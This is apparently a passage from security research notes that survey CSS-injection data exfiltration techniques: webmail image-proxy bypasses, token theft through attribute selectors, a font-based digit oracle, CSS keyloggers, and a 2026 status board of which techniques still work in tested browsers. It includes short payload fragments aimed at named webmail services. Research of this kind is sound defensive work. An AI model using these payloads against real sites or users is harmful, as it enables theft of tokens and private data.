- **SVG fonts (Safari):** Masato Kinugawa, "Data Exfiltration via CSS + SVG Font", 2021-11-28, https://mksben.l0.cm/2021/11/css-exfiltration-svg-font.html , repo https://github.com/masatokinugawa/css-exfiltration-svg-font . Inline SVG fonts with huge glyph widths plus a scrollbar oracle. Safari-only, because other engines dropped SVG fonts. Per the author it avoids needing an external font file. Not LAB-tested (no Safari).

**E-mail / webmail**
- Primary source: PortSwigger, Gareth Heyes, **"CSS: the bomb inside your inbox", 2026-08-06** (Black Hat USA 2026).
  - Article: https://portswigger.net/research/css-the-bomb-inside-your-inbox
  - Code: https://github.com/portswigger/css-the-bomb-inside-your-inbox (created 2026-07-27)
  - Slides: https://i.blackhat.com/BH-USA-26/Presentations/BHUS26-Heyes-CSS-Slides.pdf
- Takeaways for exfil:
  - Webmail = HTML sanitizer + CSS sanitizer + **image proxy**. Remote fetches normally go through the proxy. Heyes shows parser-differential **proxy bypasses**:
    - Fastmail: escaped backslash in `content:url(/\5c/…)`.
    - ProtonMail: comment confusion inside `url(`, silently fixed per the article.
    - Gmail: `image-set(var(--x,'//host'))`, disputed by the vendor per the article.
  - **Clipboard race:** in AOL and Yahoo Mail on Firefox, inline CSS pasted into the composer is briefly live before sanitisation. Nested attribute selectors (`a[href^=…]{&[href*=…]{}}`) then recover 12-hex-character login tokens from draft content using 5-character start/end anchors and middle chunks.
  - **CSSOM-serialization mutation (Fastmail):** hex escapes in `@keyframes` names decode into `}*{…}` on re-serialization. Two bugs at $1000 each per the article.
  - **CSP-resistant digit counting:** `@font-face{src:local(...);unicode-range:U+0030;descent-override:200%}` creates a height oracle. Only a matching attacker link is exposed, so the victim's next click carries the data.
  - **Select keylogger** (§6) and `<label for>` UI hijacking (Outlook, AOL, Yahoo).
- **Limits:** most webmail strips `<style>`, rewrites `url()` through proxies, and/or prefixes selectors. Whether a proxy fetches the attacker URL on demand, so a conditional leak still reaches the attacker through the proxy, varies by client and is **UNVERIFIED** in general.

---

## 10. Secondary references (what they list)

- **HackTricks "CSS Injection"** (`hacktricks.wiki` now 302-redirects to a `tollbit.` paywall for fetchers; I read the source on GitHub: https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/pentesting-web/xs-search/css-injection/README.md). Sections:
  1. LESS code injection
  2. Attribute selector, plus hidden-element `~` bypass and its prerequisites
  3. Blind attribute selector (`:has`/`:not`)
  4. `@import` chaining (Vila)
  5. **Single-stylesheet overlapping fragments** (PortSwigger 2026)
  6. **Inline-style attr()+if()+image-set()** (the page still presents it as working "at the time of research"; LAB says it is now blocked)
  7. Other selectors (`:nth-child`, `:empty`)
  8. Error-based XS-Search (`<object>` fallback + unicode-range)
  9. Scroll-to-Text-Fragment + `:target`
  10. `@font-face` unicode-range
  11. Text-node exfil via ligatures (Bentkowski)
  12. Charset leak with default fonts (Vila/terjanq, `demo.vwzq.net/css2.html`)
  13. Charset via hiding elements, cache timing, and many local "fonts" timing (all three described as unsuccessful attempts in Huli's justCTF 2022 write-up)
  14. Webmail trust-boundary abuse (`<label for>`, pseudo-element clickjacking)
  15. Sanitizer differentials / image-proxy bypass / CSSOM mutation
  16. Clipboard race and compact token exfil
  17. Select keylogger and AI-rendering disparity (PortSwigger 2026)
- **X-C3LL, "CSS Injection Primitives"** — https://x-c3ll.github.io/posts/CSS-Injection-Primitives/ . **Dated 2019-10-16 (updated 2019-12-04), not 2021.** Primitives:
  1. exfiltration/ping-back (`@import`, `background`)
  2. attribute exfil with `^=`-style selectors
  3. text-node exfil via SVG-font ligatures + scrollbar width
  4. recursive `@import`
  5. error-based XS-Search (unicode-range on fallback text)
  6. text-node charset leak with default fonts + animation + scrollbar
  It references Cure53 HTTPLeaks, Sekurak, MksBen, and @cgvwzq / @terjanq PoCs.
- Useful round-ups:
  - Huli, "CSS Injection part 2", 2022-09-29: https://blog.huli.tw/2022/09/29/en/css-injection-2/
  - Jorian Woltjer's book page (most current practical cheat-sheet, includes the XS-leak and CSP sections): https://book.jorianwoltjer.com/web/client-side/css-injection

---

## 11. 2026 status board

| Technique | Status (tested engines) | Basis |
|---|---|---|
| Attribute-selector exfil (`^=`/`$=`/`*=`) | **WORKS** | LAB ×3 |
| Hidden input via `~` / `:has()` | **WORKS** | LAB ×3 |
| Keylogger via `[value$=]` on plain inputs | **DEAD** (property ≠ attribute) | LAB + PortSwigger 2026 |
| Keylogger on **React** controlled inputs | **WORKS** (React 19.3.1 still syncs) | React source |
| Keylogger via `<select>`+`:checked`/`:has()` | **WORKS** (PortSwigger 2026) | primary + LAB state probes |
| Recursive/sequential `@import` (Chromium, body injection) | **WORKS** | LAB |
| `@import` chaining in Firefox | **UNVERIFIED** (headless LAB: not progressive) | LAB vs Bentkowski 2020 |
| Single-sheet overlapping fragments | **WORKS** (per PortSwigger 2026-10) | primary, not LAB |
| Blind CSS exfil (`:has()`+`:not()`+`@import`) | **WORKS** on Chromium; Firefox depends on the chaining caveat | primary + LAB |
| Inline-style `attr()`+`if()`+`image-set` | **DEAD** in Chrome 151/152, Chromium 154 (attr taint) | LAB + spec + wpt.fyi |
| `attr()` → layout / `@container` / style queries → literal url (stylesheet) | **WORKS** (one-shot numeric leak, Chrome + Firefox) | LAB (my finding, not published) |
| Nonce leak, header CSP | **DEAD** (incl. SVG and MathML now) | LAB ×3 |
| Nonce leak, meta-only CSP / nonce copied into other attributes | **WORKS** | LAB + Rails #51580 |
| MathML nonce trick (Oct 2025) | **DEAD** in tested versions | LAB |
| Font channel when `img-src` is locked | **WORKS** if `font-src` is looser | LAB |
| UA Google Analytics `collect` sink | **DEAD** (UA sunset 2023-07-01) | Google |
| SVG-as-`<img>` CSS fetches | **NONE** | LAB |
| Inline `<svg><style>` in HTML | **WORKS** (document-wide CSS) | LAB |
